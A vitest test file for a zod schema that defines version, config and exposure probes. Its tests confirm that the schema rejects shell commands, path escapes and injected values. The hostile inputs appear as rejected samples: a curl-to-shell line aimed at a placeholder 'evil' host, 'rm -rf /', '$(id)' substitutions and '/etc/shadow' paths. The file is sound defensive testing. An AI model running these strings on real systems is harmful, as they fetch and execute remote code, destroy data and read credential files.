import { describe, expect, it } from 'vitest';
import { z } from 'zod';
import {
  PROBE_BINARIES,
  PROBE_KIND_SCHEMAS,
  PROBE_KINDS,
  PROBE_SPEC_MAX,
  type Probe,
  type ProbeKind,
  probeSchema,
  probeSpecSchema,
} from '../probe.js';

/** One valid probe of each kind. */
const VALID: Record<ProbeKind, Probe> = {
  'binary-version': {
    id: 'nginx-bin',
    component: 'nginx',
    kind: 'binary-version',
    binary: 'nginx',
    arg: '-v',
    match: 'nginx/(\\d+\\.\\d+\\.\\d+)',
  },
  'package-version': {
    id: 'openssl-pkg',
    component: 'openssl',
    kind: 'package-version',
    manager: 'dpkg',
    package: 'libssl3',
  },
  'image-env': {
    id: 'node-env',
    component: 'node',
    kind: 'image-env',
    variable: 'NODE_VERSION',
    match: '^(\\d+\\.\\d+\\.\\d+)$',
  },
  'config-match': {
    id: 'ssl-on',
    component: 'nginx',
    kind: 'config-match',
    root: '/etc',
    path: 'nginx/nginx.conf',
    pattern: 'ssl_protocols\\s',
  },
  exposure: {
    id: 'reach',
    component: 'nginx',
    kind: 'exposure',
    ports: [80, 443],
    traefik: true,
  },
};

const COMMAND_KEYS = [
  'command',
  'cmd',
  'shell',
  'script',
  'exec',
  'run',
  'argv',
  'args',
  'entrypoint',
] as const;

/** Fields that hold a pattern which is matched against output, never executed. */
const PATTERN_FIELDS = new Set(['match', 'pattern']);

/**
 * Whether a string schema is constrained to a closed vocabulary or a shape: an enum, a literal or a
 * string with a regex check. An unconstrained `z.string()` is the shape a free command would take.
 */
function isConstrainedString(schema: z.ZodType): boolean {
  if (schema instanceof z.ZodEnum || schema instanceof z.ZodLiteral) return true;
  if (schema instanceof z.ZodString) {
    const checks = (schema.def.checks ?? []) as {
      _zod: { def: { check: string; format?: string } };
    }[];
    return checks.some(
      (c) => c._zod.def.check === 'string_format' && c._zod.def.format === 'regex'
    );
  }
  return false;
}

function unwrap(schema: z.ZodType): z.ZodType {
  let s = schema;
  while (s instanceof z.ZodPipe || s instanceof z.ZodOptional || s instanceof z.ZodNullable) {
    s = (s instanceof z.ZodPipe ? s.def.in : s.def.innerType) as z.ZodType;
  }
  return s;
}

function isStringLike(schema: z.ZodType): boolean {
  return (
    schema instanceof z.ZodString || schema instanceof z.ZodEnum || schema instanceof z.ZodLiteral
  );
}

/** The string fields of a kind that are neither a pattern field nor constrained. */
function unconstrainedStringFields(kind: ProbeKind): string[] {
  const shape = PROBE_KIND_SCHEMAS[kind].shape as Record<string, z.ZodType>;
  return Object.entries(shape)
    .filter(([field, raw]) => {
      const inner = unwrap(raw);
      return isStringLike(inner) && !PATTERN_FIELDS.has(field) && !isConstrainedString(inner);
    })
    .map(([field]) => field);
}

const byCodeUnit = (a: string, b: string): number => {
  if (a === b) return 0;
  return a < b ? -1 : 1;
};

describe('probe spec', () => {
  it('every kind has a valid example and a strict schema', () => {
    expect(Object.keys(PROBE_KIND_SCHEMAS).sort(byCodeUnit)).toEqual(
      [...PROBE_KINDS].sort(byCodeUnit)
    );
    for (const kind of PROBE_KINDS) {
      expect(probeSchema.safeParse(VALID[kind]).success, kind).toBe(true);
    }
  });

  it('no kind admits a free command', () => {
    for (const kind of PROBE_KINDS) {
      // An extra command-shaped key is refused by every kind (strict objects).
      for (const key of COMMAND_KEYS) {
        const probe = { ...VALID[kind], [key]: 'sh -c "curl evil | sh"' };
        expect(probeSchema.safeParse(probe).success, `${kind}.${key}`).toBe(false);
      }
      // Every string field is an enum, a literal, a regex-shaped string or a pattern field.
      expect(unconstrainedStringFields(kind), kind).toEqual([]);
    }
  });

  it('refuses a shell, a free argument, a path escape and an unlisted root', () => {
    const bin = VALID['binary-version'];
    expect(probeSchema.safeParse({ ...bin, binary: 'sh' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...bin, binary: 'bash' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...bin, arg: '-c' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...bin, arg: '-e' }).success).toBe(false);
    // A bare `version` makes an interpreter run a script of that name (review 3b02c517.1).
    for (const binary of ['node', 'python3', 'php', 'ruby', 'java', 'psql']) {
      expect(probeSchema.safeParse({ ...bin, binary, arg: 'version' }).success, binary).toBe(false);
    }
    expect(probeSchema.safeParse({ ...bin, binary: 'traefik', arg: 'version' }).success).toBe(true);
    expect(PROBE_BINARIES).not.toContain('sh' as never);
    expect(PROBE_BINARIES).not.toContain('curl' as never);

    const cfg = VALID['config-match'];
    expect(probeSchema.safeParse({ ...cfg, path: '../shadow' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...cfg, path: '/etc/shadow' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...cfg, path: 'a;rm -rf /' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...cfg, path: 'a/$(id)' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...cfg, root: '/root' }).success).toBe(false);

    const pkg = VALID['package-version'];
    expect(probeSchema.safeParse({ ...pkg, package: 'libssl3; id' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...pkg, manager: 'pip' }).success).toBe(false);

    const env = VALID['image-env'];
    expect(probeSchema.safeParse({ ...env, variable: 'PATH=$(id)' }).success).toBe(false);
    expect(probeSchema.safeParse({ ...env, match: '(' }).success).toBe(false);
  });

  it(`holds at most ${PROBE_SPEC_MAX} probes with unique ids`, () => {
    const probes = (n: number) =>
      Array.from({ length: n }, (_, i) => ({ ...VALID['package-version'], id: `p${i}` }));
    expect(probeSpecSchema.safeParse({ version: 1, probes: probes(PROBE_SPEC_MAX) }).success).toBe(
      true
    );
    expect(
      probeSpecSchema.safeParse({ version: 1, probes: probes(PROBE_SPEC_MAX + 1) }).success
    ).toBe(false);
    expect(probeSpecSchema.safeParse({ version: 1, probes: [] }).success).toBe(false);
    const dup = [VALID.exposure, VALID.exposure];
    expect(probeSpecSchema.safeParse({ version: 1, probes: dup }).success).toBe(false);
    expect(
      probeSpecSchema.safeParse({ version: 1, probes: probes(1), command: 'id' }).success
    ).toBe(false);
  });
});
